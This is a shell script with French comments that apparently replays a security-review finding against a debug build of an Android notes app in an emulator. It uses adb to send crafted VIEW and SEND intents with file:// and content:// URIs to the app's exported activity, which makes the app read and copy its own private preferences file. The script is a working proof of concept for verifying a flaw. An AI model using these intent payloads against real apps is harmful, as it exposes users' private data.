#!/bin/sh
# R400-Z7-3 — rejoue l'attaque dans un émulateur Android déjà lancé (ANDROID_SERIAL s'il y en a plusieurs).
# Usage : z7-3-attaque-android.sh <app-debug.apk>   (le programme écrit en tête de tests/revue-400/z7-3-android-fichier-recu.test.ts,
# compilée avec --cible android --identifiant local.humalis.z7notes, puis construite par Gradle : assembleDebug)
# « am start » depuis le shell tient ici le rôle d'une autre application : n'importe laquelle peut envoyer ces intentions
# à l'activité exportée.
set -e
A="${ANDROID_HOME:-$HOME/Library/Android/sdk}/platform-tools/adb"
P=local.humalis.z7notes
texte() { "$A" shell uiautomator dump /sdcard/z7.xml >/dev/null 2>&1; "$A" shell cat /sdcard/z7.xml | python3 -c "import sys,re,html; print([html.unescape(m) for m in re.findall(r'text=\"(Recu[^\"]*)\"', sys.stdin.read())])"; }
"$A" uninstall $P >/dev/null 2>&1 || true
"$A" install -r "$1" | tail -1
"$A" shell am start -n $P/.MainActivity >/dev/null; sleep 6
"$A" shell input tap 160 493; sleep 2
echo "--- le fichier privé de l'application (ses variables gardées) :"
"$A" shell run-as $P cat shared_prefs/humalis.memoire.xml
"$A" shell "run-as $P mkdir -p cache/humalis"
"$A" shell "run-as $P sh -c 'echo bon-prive-de-commande-777 > cache/humalis/bon.txt'"
echo "--- A : « Ouvrir avec » (VIEW) vers file:// du fichier privé"
"$A" shell am start -n $P/.MainActivity -a android.intent.action.VIEW -t text/xml -d file:///data/data/$P/shared_prefs/humalis.memoire.xml >/dev/null 2>&1; sleep 4; texte
echo "--- B : partage (SEND, EXTRA_STREAM) vers file:// du fichier privé"
"$A" shell am start -n $P/.MainActivity -a android.intent.action.SEND -t text/plain --eu android.intent.extra.STREAM file:///data/data/$P/shared_prefs/humalis.memoire.xml >/dev/null 2>&1; sleep 4; texte
echo "--- C : « Ouvrir avec » vers le fournisseur de fichiers de l'application elle-même"
"$A" shell am start -n $P/.MainActivity -a android.intent.action.VIEW -t text/plain -d content://$P.fichiers/humalis/bon.txt >/dev/null 2>&1; sleep 4; texte
echo "--- copies faites dans l'application :"
"$A" shell run-as $P ls cache/humalis-recus 2>&1 || true
echo "--- D (témoin) : ouvrir un fichier depuis l application Fichiers d Android (« Ouvrir avec ») marche toujours : à faire à la main."
